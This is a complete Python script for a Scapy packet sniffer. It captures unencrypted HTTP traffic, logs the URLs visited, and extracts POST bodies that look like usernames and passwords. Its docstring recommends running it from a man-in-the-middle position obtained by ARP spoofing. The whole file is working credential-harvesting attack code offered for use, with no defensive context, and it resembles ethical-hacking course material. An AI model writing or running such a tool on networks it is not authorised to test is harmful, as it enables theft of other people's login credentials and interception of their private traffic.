#!/usr/bin/env python3
"""
Packet Sniffer
==============
Captures live network traffic and extracts:
  - URLs being visited (HTTP)
  - Login credentials (username/password fields in POST requests)
  - Raw HTTP data from any unencrypted traffic

Works best in combination with ARP spoofing (MITM position).

Usage:
    python packet_sniffer.py
    python packet_sniffer.py -i eth0

Requirements:
    pip install scapy
    Must be run as root (sudo)
"""

import scapy.all as scapy
from scapy.layers import http
import argparse
import re


def get_arguments():
    parser = argparse.ArgumentParser(description="Packet Sniffer — HTTP Credential Extractor")
    parser.add_argument("-i", "--interface", dest="interface", default=None,
                        help="Network interface to sniff on (default: all)")
    return parser.parse_args()


def get_url(packet):
    """Reconstruct the full URL from an HTTP request packet."""
    host = packet[http.HTTPRequest].Host.decode(errors="ignore")
    path = packet[http.HTTPRequest].Path.decode(errors="ignore")
    return f"http://{host}{path}"


def get_login_info(packet):
    """
    Look for common credential field names in POST body.
    Returns the raw payload if any login keywords are found.
    """
    # List of common field names for username and password
    keywords = [
        "username", "user", "login", "email", "mail",
        "password", "passwd", "pass", "pwd", "secret",
        "uname", "user_name", "user_pass"
    ]

    if packet.haslayer(scapy.Raw):
        load = packet[scapy.Raw].load.decode(errors="ignore")
        # Check if any keyword appears in the payload
        for keyword in keywords:
            if keyword in load.lower():
                return load
    return None


def process_sniffed_packet(packet):
    """Called for every captured packet. Extracts URLs and credentials."""

    # Only process HTTP requests
    if packet.haslayer(http.HTTPRequest):
        url = get_url(packet)
        method = packet[http.HTTPRequest].Method.decode(errors="ignore")
        print(f"\n[HTTP {method}] {url}")

        # Check for login credentials in the packet body
        login_info = get_login_info(packet)
        if login_info:
            print("\n" + "="*60)
            print("[!] POSSIBLE CREDENTIALS FOUND:")
            print(f"    {login_info}")
            print("="*60)


def sniff(interface):
    """Start packet sniffing — filter HTTP traffic only."""
    if interface:
        print(f"[*] Sniffing on interface: {interface}")
    else:
        print("[*] Sniffing on all interfaces")
    print("[*] Capturing HTTP traffic — press CTRL+C to stop\n")

    # filter="tcp port 80" captures HTTP traffic only
    scapy.sniff(
        iface=interface,
        store=False,
        prn=process_sniffed_packet,
        filter="tcp port 80"
    )


def main():
    args = get_arguments()
    sniff(args.interface)


if __name__ == "__main__":
    main()
